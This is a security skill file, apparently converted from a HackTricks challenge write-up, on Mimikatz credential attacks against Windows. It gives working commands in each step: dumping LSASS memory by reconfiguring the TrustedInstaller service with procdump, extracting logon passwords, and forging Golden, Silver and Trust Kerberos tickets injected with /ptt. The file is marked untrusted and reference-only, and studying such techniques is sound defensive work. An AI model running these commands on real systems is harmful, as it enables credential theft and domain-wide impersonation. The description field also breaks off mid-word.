---
id: challenge-mimikatz-10e8bf
name: Mimikatz
description: From Windows 8.1 and Windows Server 2012 R2 onwards, significant measures have been implemented to safeguard against credential theft: LM hashes and plain-text passwords are no longer stored in memory to enhance security. A specific registry setting, _HKEY\_LOCAL\_MACHINE\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest "UseLogonCredential"_ must be configured with a DWORD value of 0 to disable Digest Authentication, ensuring "clear-text" passwords are not cached in LSASS. LSA Protection is introduced to shield the Local Security Authority (LSA) process from unauthorized memory readi
category: forensics
triggers: [mimikatz, memory_forensics, unknown]
tools: [file, radare2]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-65c519851ead
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Mimikatz

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-65c519851ead.json` (`TECH-38A869EC81E10902`)
**Source validation:** `imported`

## When to use

- Mimikatz
- memory_forensics
- Unknown

## Steps

### 1. Counteracting SeDebugPrivilege Removal

Administrators typically have SeDebugPrivilege, enabling them to debug programs. This privilege can be restricted to prevent unauthorized memory dumps, a common technique used by attackers to extract credentials from memory. However, even with this privilege removed, the TrustedInstaller account can still perform memory dumps using a customized service configuration: This allows the dumping of the lsass.exe memory to a file, which can then be analyzed on another system to extract credentials:

```bash
sc config TrustedInstaller binPath= "C:\\Users\\Public\\procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\lsass.dmp"
sc start TrustedInstaller
```

**Expected:** # privilege::debug # sekurlsa::minidump lsass.dmp # sekurlsa::logonpasswords

### 2. Golden Ticket Creation

A Golden Ticket allows for domain-wide access impersonation. Key command and parameters: Command: kerberos::golden Parameters: /domain: The domain name. /sid: The domain's Security Identifier (SID). /user: The username to impersonate. /krbtgt: The NTLM hash of the domain's KDC service account. /ptt: Directly injects the ticket into memory. /ticket: Saves the ticket for later use. Example:

```bash
mimikatz "kerberos::golden /user:admin /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /krbtgt:ntlmhash /ptt" exit
```

### 3. Silver Ticket Creation

Silver Tickets grant access to specific services. Key command and parameters: Command: Similar to Golden Ticket but targets specific services. Parameters: /service: The service to target (e.g., cifs, http). Other parameters similar to Golden Ticket. Example:

```bash
mimikatz "kerberos::golden /user:user /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /target:service.example.com /service:cifs /rc4:ntlmhash /ptt" exit
```

### 4. Trust Ticket Creation

Trust Tickets are used for accessing resources across domains by leveraging trust relationships. Key command and parameters: Command: Similar to Golden Ticket but for trust relationships. Parameters: /target: The target domain's FQDN. /rc4: The NTLM hash for the trust account. Example:

```bash
mimikatz "kerberos::golden /domain:child.example.com /sid:S-1-5-21-123456789-123456789-123456789 /sids:S-1-5-21-987654321-987654321-987654321-519 /rc4:ntlmhash /user:admin /service:krbtgt /target:parent.example.com /ptt" exit
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
